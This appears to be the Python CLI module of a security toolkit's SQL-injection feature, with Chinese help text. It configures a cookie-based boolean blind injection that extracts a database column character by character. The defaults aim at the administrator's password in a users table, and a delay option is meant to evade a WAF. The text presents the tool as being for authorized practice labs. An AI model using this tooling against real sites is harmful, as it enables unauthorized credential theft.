# -*- coding: utf-8 -*-
"""CLI subcommands for the ``sqli`` module."""

import argparse
import sys

from ruasecbox.modules.sqli.engine import BlindInjector


def _handle_run(args: argparse.Namespace) -> int:
    """执行一次盲注提取并输出进度。"""
    injector = BlindInjector(
        url=args.url,
        cookie_template=args.cookie_template,
        success_flag=args.success_flag,
        table=args.table,
        column=args.column,
        where_clause=args.where,
        quote=args.quote,
        comment=args.comment,
        max_length=args.max_length,
        char_min=args.char_min,
        char_max=args.char_max,
        delay=args.delay,
        timeout=args.timeout,
        retries=args.retries,
        proxy=args.proxy,
        verbose=args.verbose,
    )

    def on_progress(stage: str, data: dict) -> None:
        if stage == "length":
            print(f"[*] 目标字段长度：{data['length']}")
        elif stage == "char":
            print(f"    [{data['pos']:>3}] {data['char']}   {data['password']}")

    try:
        result = injector.run(on_progress=on_progress)
    except KeyboardInterrupt:
        print("\n[!] 已中断", file=sys.stderr)
        return 130
    except Exception as exc:  # noqa: BLE001 - CLI 顶层统一兜底
        print(f"[x] {exc}", file=sys.stderr)
        return 1

    print()
    print(f"[+] 提取结果：{result['password']}")
    print(f"[+] 共请求 {result['requests']} 次，失败 {result['errors']} 次")
    return 0


def register_subparser(subparsers: argparse._SubParsersAction) -> None:
    """Register ``ruasecbox sqli`` and its child commands."""
    parser = subparsers.add_parser(
        "sqli",
        help="Cookie 型布尔盲注提取（二分法逐字符，仅限授权靶场与自建环境）",
        description=(
            "对授权靶场或自建环境中**注入点位于 Cookie** 的布尔盲注进行二分法逐字符提取。\n"
            "URL 参数注入、请求头注入暂不支持。"
        ),
    )
    sqli_subparsers = parser.add_subparsers(dest="sqli_command", metavar="<子命令>")
    sqli_subparsers.required = True

    run_parser = sqli_subparsers.add_parser("run", help="执行一次盲注提取")
    run_parser.add_argument("--url", required=True, help="带注入点的完整 URL")
    run_parser.add_argument(
        "--cookie-template",
        required=True,
        help=(
            "Cookie 模板：把 F12 里的整条 Cookie 粘进来，在注入位置写 {payload}。"
            "例如 \"TrackingId=abc123{payload}; session=xyz\""
        ),
    )
    run_parser.add_argument(
        "--success-flag",
        default="Welcome back",
        help="判定条件为真时页面应包含的文本（默认: Welcome back）",
    )
    run_parser.add_argument("--table", default="users", help="表名（默认: users）")
    run_parser.add_argument(
        "--column",
        default="password",
        help="要提取的列名（默认: password）",
    )
    run_parser.add_argument(
        "--where",
        default="username='administrator'",
        help="WHERE 条件（默认: username='administrator'）",
    )
    run_parser.add_argument(
        "--quote",
        default="'",
        help="闭合符（默认: 单引号；数字型注入传空字符串；括号包裹可传 \"')\"）",
    )
    run_parser.add_argument(
        "--comment",
        default="--;",
        help="注释符（默认: --; ；PostgreSQL/Oracle 常用 -- ；MySQL 也可用 #）",
    )
    run_parser.add_argument(
        "--max-length",
        type=int,
        default=80,
        help="长度猜解上限（默认: 80）",
    )
    run_parser.add_argument(
        "--char-min",
        type=int,
        default=32,
        help="字符码下限（默认: 32，空格）",
    )
    run_parser.add_argument(
        "--char-max",
        type=int,
        default=126,
        help="字符码上限（默认: 126）",
    )
    run_parser.add_argument(
        "--delay",
        type=float,
        default=0.0,
        help="每次请求间隔秒数，防 WAF 用（默认: 0）",
    )
    run_parser.add_argument(
        "--timeout",
        type=float,
        default=10.0,
        help="单次请求超时秒数（默认: 10.0）",
    )
    run_parser.add_argument(
        "--retries",
        type=int,
        default=2,
        help="网络失败重试次数（默认: 2）",
    )
    run_parser.add_argument(
        "--proxy",
        default="",
        help="代理地址，如 http://127.0.0.1:17890（默认直连）",
    )
    run_parser.add_argument(
        "-v",
        "--verbose",
        action="store_true",
        help="打印每次请求的 payload 与响应",
    )
    run_parser.set_defaults(handler=_handle_run)
